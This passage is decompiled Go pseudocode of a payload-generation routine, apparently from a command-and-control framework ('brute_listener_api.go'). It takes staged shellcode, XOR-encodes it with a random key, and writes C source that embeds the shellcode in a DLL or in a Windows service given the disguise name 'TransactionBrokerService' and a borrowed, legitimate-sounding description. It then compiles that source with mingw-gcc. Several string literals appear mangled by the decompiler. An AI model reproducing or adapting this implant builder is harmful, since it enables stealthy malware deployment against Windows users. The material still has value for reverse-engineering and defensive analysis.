                 (_DWORD)v215,
                 v216,
                 (unsigned int)"badger generated for '",
                 22,
                 (_DWORD)v308,
                 v255,
                 (unsigned int)"' saved to ",
                 11,
                 v314,
                 v270);
        v311 = (uint8 *)v379._0;
        v262 = v379._1;
        v291 = runtime.makemap_small(v379._0);
        v173 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v291, "access", 6);
        *v173 = &RTYPE_bool;
        if ( dword_B89DB0 != 0 )
        {
          v174 = (void *)v173[1];
          *runtime.gcWriteBarrier1() = v174;
        }
        v173[1] = &unk_B2D6C8;
        v175 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v291, "status", 6);
        *v175 = &RTYPE_bool;
        if ( dword_B89DB0 != 0 )
        {
          v176 = (void *)v175[1];
          *runtime.gcWriteBarrier1() = v176;
        }
        v175[1] = &unk_B2D6C8;
        v317 = runtime.convT64(v275);
        v177 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v291, "task", 4);
        *v177 = &RTYPE_int;
        if ( dword_B89DB0 != 0 )
        {
          v179 = runtime.gcWriteBarrier2();
          v178 = v317;
          *v179 = (void *)v317;
          v179[1] = (void *)v177[1];
        }
        else
        {
          v178 = v317;
        }
        v177[1] = v178;
        v317 = runtime.convT64(v253);
        v180 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v291, "ptype", 5);
        *v180 = &RTYPE_int;
        if ( dword_B89DB0 != 0 )
        {
          v182 = runtime.gcWriteBarrier2();
          v181 = v317;
          *v182 = (void *)v317;
          v182[1] = (void *)v180[1];
        }
        else
        {
          v181 = v317;
        }
        v180[1] = v181;
        v317 = runtime.convTstring(v309, v258);
        v183 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v291, "payload_dat", 11);
        *v183 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v185 = runtime.gcWriteBarrier2();
          v184 = v317;
          *v185 = (void *)v317;
          v185[1] = (void *)v183[1];
        }
        else
        {
          v184 = v317;
        }
        v183[1] = v184;
        v317 = runtime.convTstring(v314, v270);
        v186 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v291, "save_path", 9);
        *v186 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v188 = runtime.gcWriteBarrier2();
          v187 = v317;
          *v188 = (void *)v317;
          v188[1] = (void *)v186[1];
        }
        else
        {
          v187 = v317;
        }
        v186[1] = v187;
        if ( (unsigned __int64)v253 <= 2 || (unsigned __int64)(v253 - 4) <= 1 || (unsigned __int64)(v253 - 7) <= 0xB )
        {
          v335 = (`struct { F uintptr; .autotmp_184 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_184 string }`);
          v335->.F = (uintptr)main.br_payloadgen.func15;
          v335->.autotmp_184.len = v262;
          if ( dword_B89DB0 != 0 )
          {
            v190 = runtime.gcWriteBarrier1();
            v189 = v311;
            *v190 = v311;
          }
          else
          {
            v189 = v311;
          }
          v335->.autotmp_184.str = v189;
          runtime.newproc(v335);
        }
        v66 = v291;
        goto LABEL_132;
      }
    }
LABEL_43:
    switch ( v253 )
    {
      case 1LL:
      case 11LL:
      case 15LL:
        if ( v257 != 0 )
        {
          v25 = (_QWORD *)runtime.mapaccess1_faststr(
                            &`RTYPE_map[string]map[string][]uint8`,
                            qword_B59158,
                            "stage_core_rtl",
                            14);
          v26 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v25, &unk_84C120, 3);
          v344 = main.convert_shellcode(*v26, v26[1], v26[2], 0);
          runtime.concatstring4(0, sX48X83Xe4Xf0.str, sX48X83Xe4Xf0.len, v298, v238, v309, v258, v344._0, v344._1);
        }
        else
        {
          v23 = (_QWORD *)runtime.mapaccess1_faststr(
                            &`RTYPE_map[string]map[string][]uint8`,
                            qword_B59158,
                            "stage_core_rtl",
                            14);
          v24 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v23, &unk_84C11D, 3);
          v343 = main.convert_shellcode(*v24, v24[1], v24[2], 0);
          runtime.concatstring4(0, sX83Xe4Xf8.str, sX83Xe4Xf8.len, v298, v238, v309, v258, v343._0, v343._1);
        }
        v216 = v262;
        v215 = v311;
        break;
      case 2LL:
      case 12LL:
      case 16LL:
        if ( v257 != 0 )
        {
          v29 = (_QWORD *)runtime.mapaccess1_faststr(
                            &`RTYPE_map[string]map[string][]uint8`,
                            qword_B59158,
                            "stage_core_wait",
                            15);
          v30 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v29, &unk_84C120, 3);
          v346 = main.convert_shellcode(*v30, v30[1], v30[2], 0);
          runtime.concatstring4(0, sX48X83Xe4Xf0.str, sX48X83Xe4Xf0.len, v298, v238, v309, v258, v346._0, v346._1);
        }
        else
        {
          v27 = (_QWORD *)runtime.mapaccess1_faststr(
                            &`RTYPE_map[string]map[string][]uint8`,
                            qword_B59158,
                            "stage_core_wait",
                            15);
          v28 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v27, &unk_84C11D, 3);
          v345 = main.convert_shellcode(*v28, v28[1], v28[2], 0);
          runtime.concatstring4(0, sX83Xe4Xf8.str, sX83Xe4Xf8.len, v298, v238, v309, v258, v345._0, v345._1);
        }
        v216 = v262;
        v215 = v311;
        break;
      case 8LL:
      case 13LL:
      case 17LL:
        v347 = runtime.concatstring2(0, v399._0, v399._1, "stealth ", 8);
        v311 = (uint8 *)v347._0;
        v262 = v347._1;
        if ( v257 != 0 )
        {
          v33 = (_QWORD *)runtime.mapaccess1_faststr(
                            &`RTYPE_map[string]map[string][]uint8`,
                            qword_B59158,
                            "stage_core_stealth_rtl",
                            22);
          v34 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v33, &unk_84C120, 3);
          v349 = main.convert_shellcode(*v34, v34[1], v34[2], 0);
          runtime.concatstring4(0, sX48X83Xe4Xf0.str, sX48X83Xe4Xf0.len, v298, v238, v309, v258, v349._0, v349._1);
        }
        else
        {
          v31 = (_QWORD *)runtime.mapaccess1_faststr(
                            &`RTYPE_map[string]map[string][]uint8`,
                            qword_B59158,
                            "stage_core_stealth_rtl",
                            22);
          v32 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v31, &unk_84C11D, 3);
          v348 = main.convert_shellcode(*v32, v32[1], v32[2], 0);
          runtime.concatstring4(0, sX83Xe4Xf8.str, sX83Xe4Xf8.len, v298, v238, v309, v258, v348._0, v348._1);
        }
        v216 = v262;
        v215 = v311;
        break;
      case 9LL:
      case 14LL:
      case 18LL:
        v350 = runtime.concatstring2(0, v399._0, v399._1, "stealth ", 8);
        v311 = (uint8 *)v350._0;
        v262 = v350._1;
        if ( v257 != 0 )
        {
          v37 = (_QWORD *)runtime.mapaccess1_faststr(
                            &`RTYPE_map[string]map[string][]uint8`,
                            qword_B59158,
                            "stage_core_stealth_wait",
                            23);
          v38 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v37, &unk_84C120, 3);
          v352 = main.convert_shellcode(*v38, v38[1], v38[2], 0);
          runtime.concatstring4(0, sX48X83Xe4Xf0.str, sX48X83Xe4Xf0.len, v298, v238, v309, v258, v352._0, v352._1);
        }
        else
        {
          v35 = (_QWORD *)runtime.mapaccess1_faststr(
                            &`RTYPE_map[string]map[string][]uint8`,
                            qword_B59158,
                            "stage_core_stealth_wait",
                            23);
          v36 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v35, &unk_84C11D, 3);
          v351 = main.convert_shellcode(*v36, v36[1], v36[2], 0);
          runtime.concatstring4(0, sX83Xe4Xf8.str, sX83Xe4Xf8.len, v298, v238, v309, v258, v351._0, v351._1);
        }
        v216 = v262;
        v215 = v311;
        break;
      default:
        break;
    }
    v311 = v215;
    v262 = v216;
    strings.Replace(2, 0, v22, &unk_84BFF9, 0, -1);
    v385 = runtime.stringtoslicebyte(v284);
    v301 = v385._0;
    v241 = v385._2;
    v40 = `encoding/hex.Decode`(v385._0, v385._1, v39, v241, v241);
    if ( v241 < v40 )
      runtime.panicSliceAcap(v40, v42, v40);
    if ( v42 != 0 )
    {
      v322 = 0;
      *(_QWORD *)&v322 = *(_QWORD *)(v42 + 8);
      *((_QWORD *)&v322 + 1) = v41;
      v353 = fmt.Sprintf("Error generating payload: %s", 28, &v322, 1, 1);
      v275 = v353._1;
      v316.cap = v353._0;
      v332 = (`struct { F uintptr; .autotmp_180 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_176 string }`);
      v332->.F = (uintptr)main.br_payloadgen.func3;
      v332->.autotmp_180.len = v275;
      if ( dword_B89DB0 != 0 )
        goto LABEL_248;
      cap = (uint8 *)v316.cap;
LABEL_249:
      v332->.autotmp_180.str = cap;
      v206 = runtime.newproc(v332);
      return runtime.deferreturn(v206, v208, v207, v209, v210, v211, v212, v213, v214);
    }
    v354 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v301, v40, v241);
    v218 = v354._1;
    v217 = v354._0;
    LODWORD(v216) = v262;
    LODWORD(v215) = (_DWORD)v311;
    goto LABEL_204;
  }
  if ( (unsigned __int64)v253 <= 2 )
    goto LABEL_43;
  if ( v253 < 4 )
    goto LABEL_204;
LABEL_66:
  if ( v257 == 0 )
  {
    v55 = (_QWORD *)runtime.mapaccess1_faststr(
                      &`RTYPE_map[string]map[string][]uint8`,
                      qword_B59158,
                      "stage_core_rtl",
                      14);
    v56 = (signed __int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v55, &unk_84C11D, 3);
    v304.cap = *v56;
    v246 = v56[1];
    v248 = v56[2];
    v387 = runtime.stringtoslicebyte(v283);
    v300 = v387._0;
    v240 = v387._2;
    v58 = `encoding/hex.Decode`(v387._0, v387._1, v57, v240, v240);
    if ( v240 < v58 )
      runtime.panicSliceAcap(v58, v60, v58);
    if ( v60 != 0 )
    {
      v322 = 0;
      *(_QWORD *)&v322 = *(_QWORD *)(v60 + 8);
      *((_QWORD *)&v322 + 1) = v59;
      v357 = fmt.Sprintf("Error generating payload: %s", 28, &v322, 1, 1);
      v275 = v357._1;
      v316.cap = v357._0;
      v332 = (`struct { F uintptr; .autotmp_180 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_177 string }`);
      v332->.F = (uintptr)main.br_payloadgen.func4;
      v332->.autotmp_180.len = v275;
      if ( dword_B89DB0 != 0 )
        goto LABEL_248;
      cap = (uint8 *)v316.cap;
    }
    else
    {
      v261 = v58;
      v61 = 0;
      v62 = 0;
      v63 = 0;
      while ( 1 )
      {
        v258 = v62;
        v309 = v63;
        if ( v58 <= v61 )
          break;
        v267 = v61;
        v322 = 0;
        v106 = *(unsigned __int8 *)(v300 + v61);
        *(_QWORD *)&v322 = &RTYPE_uint8;
        *((_QWORD *)&v322 + 1) = (char *)&unk_B2D6C0 + 8 * v106;
        v360 = fmt.Sprintf("\\x%02x", 6, &v322, 1, 1);
        v361 = runtime.concatstring2(0, v309, v258, v360._0, v360._1);
        v61 = v267 + 1;
        v62 = v361._1;
        v63 = v361._0;
        v58 = v261;
      }
      v362 = main.convert_shellcode(v304.cap, v246, v248, 0);
      runtime.concatstring4(0, sX83Xe4Xf8.str, sX83Xe4Xf8.len, v298, v238, v309, v258, v362._0, v362._1);
      strings.Replace(2, 0, v107, &unk_84BFF9, 0, -1);
      v388 = runtime.stringtoslicebyte(v282);
      v313 = v388._0;
      v269 = v388._2;
      v109 = `encoding/hex.Decode`(v388._0, v388._1, v108, v269, v269);
      if ( v269 < v109 )
        runtime.panicSliceAcap(v109, v111, v109);
      if ( v111 == 0 )
      {
        v112 = v313;
        v113 = v262;
        v114 = v311;
        goto LABEL_141;
      }
      v322 = 0;
      *(_QWORD *)&v322 = *(_QWORD *)(v111 + 8);
      *((_QWORD *)&v322 + 1) = v110;
      v363 = fmt.Sprintf("Error generating payload: %s", 28, &v322, 1, 1);
      v275 = v363._1;
      v316.cap = v363._0;
      v332 = (`struct { F uintptr; .autotmp_180 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_178 string }`);
      v332->.F = (uintptr)main.br_payloadgen.func5;
      v332->.autotmp_180.len = v275;
      if ( dword_B89DB0 != 0 )
        goto LABEL_248;
      cap = (uint8 *)v316.cap;
    }
    goto LABEL_249;
  }
  if ( v253 == 10 )
  {
    v355 = runtime.concatstring2(0, v399._0, v399._1, "stealth ", 8);
    v311 = (uint8 *)v355._0;
    v262 = v355._1;
    v44 = (_QWORD *)runtime.mapaccess1_faststr(
                      &`RTYPE_map[string]map[string][]uint8`,
                      qword_B59158,
                      "stage_core_stealth_rtl",
                      22);
  }
  else
  {
    v44 = (_QWORD *)runtime.mapaccess1_faststr(
                      &`RTYPE_map[string]map[string][]uint8`,
                      qword_B59158,
                      "stage_core_rtl",
                      14);
  }
  v45 = (signed __int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v44, &unk_84C120, 3);
  v46 = *v45;
  v47 = v45[1];
  v247 = v45[2];
  v245 = v47;
  v304.len = v46;
  v386 = runtime.stringtoslicebyte(v281);
  v299 = v386._0;
  v239 = v386._2;
  v49 = `encoding/hex.Decode`(v386._0, v386._1, v48, v239, v239);
  if ( v239 < v49 )
    runtime.panicSliceAcap(v49, v51, v49);
  if ( v51 != 0 )
  {
    v322 = 0;
    *(_QWORD *)&v322 = *(_QWORD *)(v51 + 8);
    *((_QWORD *)&v322 + 1) = v50;
    v356 = fmt.Sprintf("Error generating payload: %s", 28, &v322, 1, 1);
    v275 = v356._1;
    v316.cap = v356._0;
    v332 = (`struct { F uintptr; .autotmp_180 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_179 string }`);
    v332->.F = (uintptr)main.br_payloadgen.func6;
    v332->.autotmp_180.len = v275;
    if ( dword_B89DB0 != 0 )
      goto LABEL_248;
    cap = (uint8 *)v316.cap;
    goto LABEL_249;
  }
  v260 = v49;
  v52 = 0;
  v53 = 0;
  v54 = 0;
  while ( 1 )
  {
    v309 = v54;
    v258 = v53;
    if ( v49 <= v52 )
      break;
    v266 = v52;
    v322 = 0;
    v200 = *(unsigned __int8 *)(v299 + v52);
    *(_QWORD *)&v322 = &RTYPE_uint8;
    *((_QWORD *)&v322 + 1) = (char *)&unk_B2D6C0 + 8 * v200;
    v380 = fmt.Sprintf("\\x%02x", 6, &v322, 1, 1);
    v381 = runtime.concatstring2(0, v309, v258, v380._0, v380._1);
    v52 = v266 + 1;
    v53 = v381._1;
    v54 = v381._0;
    v49 = v260;
  }
  v382 = main.convert_shellcode(v304.len, v245, v247, 0);
  runtime.concatstring4(0, sX48X83Xe4Xf0.str, sX48X83Xe4Xf0.len, v298, v238, v309, v258, v382._0, v382._1);
  strings.Replace(2, 0, v201, &unk_84BFF9, 0, -1);
  v392 = runtime.stringtoslicebyte(v280);
  v269 = v392._2;
  v313 = v392._0;
  v109 = `encoding/hex.Decode`(v392._0, v392._1, v202, v269, v269);
  if ( v269 < v109 )
    runtime.panicSliceAcap(v109, v204, v109);
  if ( v204 != 0 )
  {
    v322 = 0;
    *(_QWORD *)&v322 = *(_QWORD *)(v204 + 8);
    *((_QWORD *)&v322 + 1) = v203;
    v383 = fmt.Sprintf("Error generating payload: %s", 28, &v322, 1, 1);
    v275 = v383._1;
    v316.cap = v383._0;
    v332 = (`struct { F uintptr; .autotmp_180 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_180 string }`);
    v332->.F = (uintptr)main.br_payloadgen.func7;
    v332->.autotmp_180.len = v275;
    if ( dword_B89DB0 == 0 )
    {
      cap = (uint8 *)v316.cap;
      goto LABEL_249;
    }
LABEL_248:
    v205 = runtime.gcWriteBarrier1();
    cap = (uint8 *)v316.cap;
    *v205 = (void *)v316.cap;
    goto LABEL_249;
  }
  v112 = v313;
  v113 = v262;
  v114 = v311;
LABEL_141:
  v268 = v109;
  v262 = v113;
  v311 = v114;
  v313 = v112;
  main.GenRandomBytes(8);
  v389 = runtime.stringtoslicebyte(v279);
  v219 = v389._0;
  v220 = v389._1;
  v290 = v389._0;
  v115 = 0;
  v116 = 0;
  v117 = 0;
  while ( 1 )
  {
    v230 = v116;
    v289 = v117;
    if ( (__int64)v220 <= v115 )
      break;
    v265 = v115;
    v322 = 0;
    v118 = *(unsigned __int8 *)(v115 + v219);
    *(_QWORD *)&v322 = &RTYPE_uint8;
    *((_QWORD *)&v322 + 1) = (char *)&unk_B2D6C0 + 8 * v118;
    v364 = fmt.Sprintf("\\x%02x", 6, &v322, 1, 1);
    v365 = runtime.concatstring2(0, v289, v230, v364._0, v364._1);
    v115 = v265 + 1;
    v116 = v365._1;
    v117 = v365._0;
    v219 = v290;
    v220 = v389._1;
  }
  v119 = v313;
  v120 = v268;
  v121 = 0;
  v122 = 0;
  v123 = 0;
  v124 = 0;
  while ( 1 )
  {
    v309 = v124;
    v258 = v123;
    if ( v120 <= v121 )
      break;
    v125 = *(_BYTE *)(v119 + v121);
    if ( v220 <= v122 )
      runtime.panicIndex(v122, v220, v220);
    v264 = v121;
    v231 = v122;
    v126 = *(_BYTE *)(v122 + v219) ^ v125;
    *(_QWORD *)&v322 = &RTYPE_uint8;
    *((_QWORD *)&v322 + 1) = (char *)&unk_B2D6C0 + 8 * v126;
    v366 = fmt.Sprintf("\\x%02x", 6, &v322, 1, 1);
    v367 = runtime.concatstring2(0, v309, v258, v366._0, v366._1);
    if ( v231 == 7 )
      v127 = 0;
    else
      v127 = v231 + 1;
    v121 = v264 + 1;
    v119 = v313;
    v120 = v268;
    v122 = v127;
    v123 = v367._1;
    v124 = v367._0;
    v219 = v290;
    v220 = v389._1;
  }
  v128 = main.GenNonce(v219);
  if ( v129 < 8 )
    runtime.panicSliceAlen(v128, v129, 8);
  v368 = runtime.concatstring2(v278, "/tmp/-Wall", 5, v128, 8);
  v306 = v368._0;
  v251 = v368._1;
  v369 = runtime.concatstring2(0, v368._0, v368._1, &unk_84BFF5, 2);
  v303 = v369._0;
  v242 = v369._1;
  v370 = runtime.concatstring2(0, v306, v251, &unk_84BFF7, 2);
  v316.len = v370._0;
  v273 = v370._1;
  if ( v253 == 4 )
  {
    v371 = runtime.concatstring2(0, v306, v251, ".dll", 4);
    v221 = v371._0;
    v222 = v371._1;
  }
  else
  {
    v372 = runtime.concatstring2(0, v306, v251, ".exe-m32-m64", 4);
    v221 = v372._0;
    v222 = v372._1;
  }
  v307 = v221;
  v254 = v222;
  if ( v253 == 4 )
  {
    v336 = strconv.FormatInt(v268, 10);
    LODWORD(v223) = v336._0;
    LODWORD(v224) = v336._1;
    v325[0] = "#include <windows.h>\n#include <stdio.h>\n\nint SHELLCODE_SIZE = ";
    v325[1] = 62;
    v325[2] = v223;
    v325[3] = v224;
    v325[4] = ";\n\nunsigned char SHELLCODE_BUFFER[] = \"";
    v325[5] = 39;
    v325[6] = v309;
    v325[7] = v258;
    v325[8] = "\";\nunsigned char KEY_BUFFER[] = \"";
    v325[9] = 33;
    v325[10] = v289;
    v325[11] = v230;
    v325[12] = "\";\n-O2-Os";
    v325[13] = 3;
    runtime.concatstrings(0, v325, 7, 7);
    v390 = runtime.stringtoslicebyte(v277);
    v225 = (uint8 *)v390._0;
    v226 = v390._1;
    v227 = v390._2;
  }
  else
  {
    v373 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v318, "svc_name", 8);
    if ( v373._1 != 0 )
    {
      if ( *(RTYPE **)v373._0 != &RTYPE_string )
        runtime.panicdottypeE(*(_QWORD *)v373._0, &RTYPE_string, &`RTYPE_interface {}`);
      v130 = *(_QWORD *)(v373._0 + 8LL);
      v131 = *(_QWORD *)(v130 + 8);
      v132 = *(const char **)v130;
      if ( v131 == 2 && *(_WORD *)v132 == 16718 )
      {
        v131 = 24;
        v132 = "TransactionBrokerService";
      }
      else if ( v131 == 0 )
      {
        v131 = 24;
        v132 = "TransactionBrokerService";
      }
    }
    else
    {
      v131 = 24;
      v132 = "TransactionBrokerService";
    }
    v236 = v131;
    v296 = v132;
    v374 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v318, "svc_desc", 8);
    if ( v374._1 != 0 )
    {
      if ( *(RTYPE **)v374._0 != &RTYPE_string )
        runtime.panicdottypeE(*(_QWORD *)v374._0, &RTYPE_string, &`RTYPE_interface {}`);
      v133 = *(_QWORD *)(v374._0 + 8LL);
      v134 = *(_QWORD *)(v133 + 8);
      v135 = *(const char **)v133;
      if ( v134 == 2 && *(_WORD *)v135 == 16718 )
      {
        v134 = 372;
        v135 = "Manages universal application core process that in Windows 8 and continues in Windows 10. It is used to d"
               "etermine whether universal apps installed from the Windows Store are declaring all of their permissions, "
               "like being able to access your telemetry, location or microphone. It helps to transact records of your un"
               "iversal apps with the trust and privacy settings of user.";
      }
      else if ( v134 == 0 )
      {
        v134 = 372;
        v135 = "Manages universal application core process that in Windows 8 and continues in Windows 10. It is used to d"
               "etermine whether universal apps installed from the Windows Store are declaring all of their permissions, "
               "like being able to access your telemetry, location or microphone. It helps to transact records of your un"
               "iversal apps with the trust and privacy settings of user.";
      }
    }
    else
    {
      v134 = 372;
      v135 = "Manages universal application core process that in Windows 8 and continues in Windows 10. It is used to det"
             "ermine whether universal apps installed from the Windows Store are declaring all of their permissions, like"
             " being able to access your telemetry, location or microphone. It helps to transact records of your universa"
             "l apps with the trust and privacy settings of user.";
    }
    v297 = v135;
    v237 = v134;
    v337 = strconv.FormatInt(v268, 10);
    LODWORD(v228) = v337._0;
    LODWORD(v229) = v337._1;
    v326[0] = "#include <windows.h>\n#include <stdio.h>\n\nCHAR SERVICE_NAME[] = \"";
    v326[1] = 64;
    v326[2] = v296;
    v326[3] = v236;
    v326[4] = "\";\nCHAR SERVICE_DESCR[] = \"";
    v326[5] = 27;
    v326[6] = v297;
    v326[7] = v237;
    v326[8] = "\";\n\nint SHELLCODE_SIZE = ";
    v326[9] = 25;
    v326[10] = v228;
    v326[11] = v229;
    v326[12] = ";\n\nunsigned char SHELLCODE_BUFFER[] = \"";
    v326[13] = 39;
    v326[14] = v309;
    v326[15] = v258;
    v326[16] = "\";\nunsigned char KEY_BUFFER[] = \"";
    v326[17] = 33;
    v326[18] = v289;
    v326[19] = v230;
    v326[20] = "\";\n-O2-Os";
    v326[21] = 3;
    runtime.concatstrings(0, v326, 11, 11);
    v391 = runtime.stringtoslicebyte(v276);
    v225 = (uint8 *)v391._0;
    v226 = v391._1;
    v227 = v391._2;
  }
  v304.array = v225;
  v243 = v226;
  v244 = v227;
  v375 = os.OpenFile(v303, v242, 66, 384);
  if ( v375._1 != 0 )
  {
    v191 = runtime.newproc(off_895678);
    return runtime.deferreturn(v191, v193, v192, v194, v195, v196, v197, v198, v199);
  }
  else
  {
    v302 = (`*os.File`)v375._0;
    v321[0] = main.br_payloadgen.func9;
    v321[1] = v375._0;
    v288 = v321;
    v142 = runtime.deferprocStack((unsigned int)&v287, 0, (unsigned int)v321, v136, v137, v138, v139, v140, v141);
    if ( v142 != 0 )
      return runtime.deferreturn(v142, v144, v143, v145, v146, v147, v148, v149, v150);
    v400.array = v304.array;
    v400.len = v243;
    v400.cap = v244;
    if ( `os.(*File).Write`(v302, v400)._1.tab != nullptr )
    {
      runtime.newproc(off_895658);
      v398 = os.Remove(v303, v242);
      return runtime.deferreturn(v398._0, v398._1, v398._2, v398._3, v398._4, v398._5, v398._6, v398._7, v398._8);
    }
    if ( v253 == 4 )
    {
      if ( v257 != 0 )
      {
        v156 = (_QWORD *)runtime.mapaccess1_faststr(
                           &`RTYPE_map[string]map[string][]uint8`,
                           qword_B59150,
                           "dllbase_o",
                           9);
        v152 = runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v156, &unk_84C120, 3);
      }
      else
      {
        v151 = (_QWORD *)runtime.mapaccess1_faststr(
                           &`RTYPE_map[string]map[string][]uint8`,
                           qword_B59150,
                           "dllbase_o",
                           9);
        v152 = runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v151, &unk_84C11D, 3);
      }
      v153 = *(uint8 **)v152;
      v154 = *(_QWORD *)(v152 + 8);
      v155 = *(_QWORD *)(v152 + 16);
    }
    else
    {
      if ( v257 != 0 )
      {
        v159 = (_QWORD *)runtime.mapaccess1_faststr(
                           &`RTYPE_map[string]map[string][]uint8`,
                           qword_B59150,
                           "svcbase_o",
                           9);
        v158 = runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v159, &unk_84C120, 3);
      }
      else
      {
        v157 = (_QWORD *)runtime.mapaccess1_faststr(
                           &`RTYPE_map[string]map[string][]uint8`,
                           qword_B59150,
                           "svcbase_o",
                           9);
        v158 = runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v157, &unk_84C11D, 3);
      }
      v153 = *(uint8 **)v158;
      v154 = *(_QWORD *)(v158 + 8);
      v155 = *(_QWORD *)(v158 + 16);
    }
    v272 = v155;
    v271 = v154;
    v316.array = v153;
    v376 = os.OpenFile(v316.len, v273, 66, 384);
    if ( v376._1 != 0 )
    {
      runtime.newproc(off_895660);
      v397 = os.Remove(v303, v242);
      return runtime.deferreturn(v397._0, v397._1, v397._2, v397._3, v397._4, v397._5, v397._6, v397._7, v397._8);
    }
    v315 = (`*os.File`)v376._0;
    v320[0] = main.br_payloadgen.func12;
    v320[1] = v376._0;
    v286 = v320;
    v142 = runtime.deferprocStack((unsigned int)&v285, 0, (unsigned int)v320, v160, v161, v162, v163, v164, v165);
    if ( v142 != 0 )
      return runtime.deferreturn(v142, v144, v143, v145, v146, v147, v148, v149, v150);
    v401.array = v316.array;
    v401.len = v271;
    v401.cap = v272;
    if ( `os.(*File).Write`(v315, v401)._1.tab == nullptr )
    {
      if ( v253 == 4 )
      {
        if ( v257 != 0 )
        {
          qmemcpy(v328, unk_91C578, 304);
          v328[0] = v316.len;
          v328[1] = v273;
          v328[2] = v303;
          v328[3] = v242;
          v328[36] = v307;
          v328[37] = v254;
          v166 = (`os/exec.Cmd` *)`os/exec.Command`("x86_64-w64-mingw32-gcc", 22, v328, 19, 19);
        }
        else
        {
          qmemcpy(v328, unk_91C448, 304);
          v328[0] = v316.len;
          v328[1] = v273;
          v328[2] = v303;
          v328[3] = v242;
          v328[36] = v307;
          v328[37] = v254;
          v166 = (`os/exec.Cmd` *)`os/exec.Command`("i686-w64-mingw32-gcc", 20, v328, 19, 19);
        }
      }
      else if ( v257 != 0 )
      {
        qmemcpy(v327, unk_91BED8, sizeof(v327));
        v327[0] = v316.len;
        v327[1] = v273;
        v327[2] = v303;
        v327[3] = v242;
        v327[32] = v307;
        v327[33] = v254;
        v166 = (`os/exec.Cmd` *)`os/exec.Command`("x86_64-w64-mingw32-gcc", 22, v327, 17, 17);
      }
      else
      {
        qmemcpy(v327, unk_91BDC8, sizeof(v327));
        v327[0] = v316.len;
        v327[1] = v273;
        v327[2] = v303;
        v327[3] = v242;
        v327[32] = v307;
        v327[33] = v254;
        v166 = (`os/exec.Cmd` *)`os/exec.Command`("i686-w64-mingw32-gcc", 20, v327, 17, 17);
      }
      v394 = `os/exec.(*Cmd).Output`(v166);
      if ( v394._1.tab != nullptr )
      {
        array = v394._0.array;
        len = v394._0.len;
        v250 = v394._0.cap;
        v384 = ((_2__QWORDs (__golang *)(void *))*((_QWORD *)v394._1.tab + 3))(v394._1.data);
        v323 = 0;
        v324 = 0;
        v167 = runtime.convTstring(v384._0, v384._1);
        *(_QWORD *)&v323 = &RTYPE_string;
        *((_QWORD *)&v323 + 1) = v167;
        v168 = runtime.convTslice(array, len, v250);
        *(_QWORD *)&v324 = &`RTYPE_[]uint8`;
        *((_QWORD *)&v324 + 1) = v168;
        v377 = fmt.Sprintf("Do you have mingw-w64/mingw-w32 installed?: %s: %s", 50, &v323, 2, 2);
        v274 = v377._1;
        v316.cap = v377._0;
        v334 = (`struct { F uintptr; .autotmp_183 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_183 string }`);
        v334->.F = (uintptr)main.br_payloadgen.func14;
        v334->.autotmp_183.len = v274;
        if ( dword_B89DB0 != 0 )
        {
          v170 = runtime.gcWriteBarrier1();
          v169 = (uint8 *)v316.cap;
          *v170 = (void *)v316.cap;
        }
        else
        {
          v169 = (uint8 *)v316.cap;
        }
        v334->.autotmp_183.str = v169;
        runtime.newproc(v334);
        v171 = v258;
        v172 = v309;
      }
      else
      {
        File = os.ReadFile(v307, v254, v394._0.cap, 0, v394._1.data);
        if ( File._3 != 0 )
          runtime.gopanic(*(_QWORD *)(File._3 + 8LL), File._4);
        v378 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, File._0, File._1, File._2);
        v172 = v378._0;
        v171 = v378._1;
      }
      v258 = v171;
      v309 = v172;
      os.Remove(v303, v242);
      os.Remove(v316.len, v273);
      os.Remove(v307, v254);
      LODWORD(v216) = v262;
      LODWORD(v215) = (_DWORD)v311;
      v218 = v258;
      v217 = v309;
      goto LABEL_204;
    }
    runtime.newproc(off_895668);
    os.Remove(v303, v242);
    v396 = os.Remove(v316.len, v273);
    return runtime.deferreturn(v396._0, v396._1, v396._2, v396._3, v396._4, v396._5, v396._6, v396._7, v396._8);
  }
}


/* ---- main.br_payloadgen.func1  @ ./brute_listener_api.go:3826  ---- */


/* ---- main.br_payloadgen.func2  @ ./brute_listener_api.go:3828  ---- */
// main.br_payloadgen.func2
__int64 __golang main.br_payloadgen.func2(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
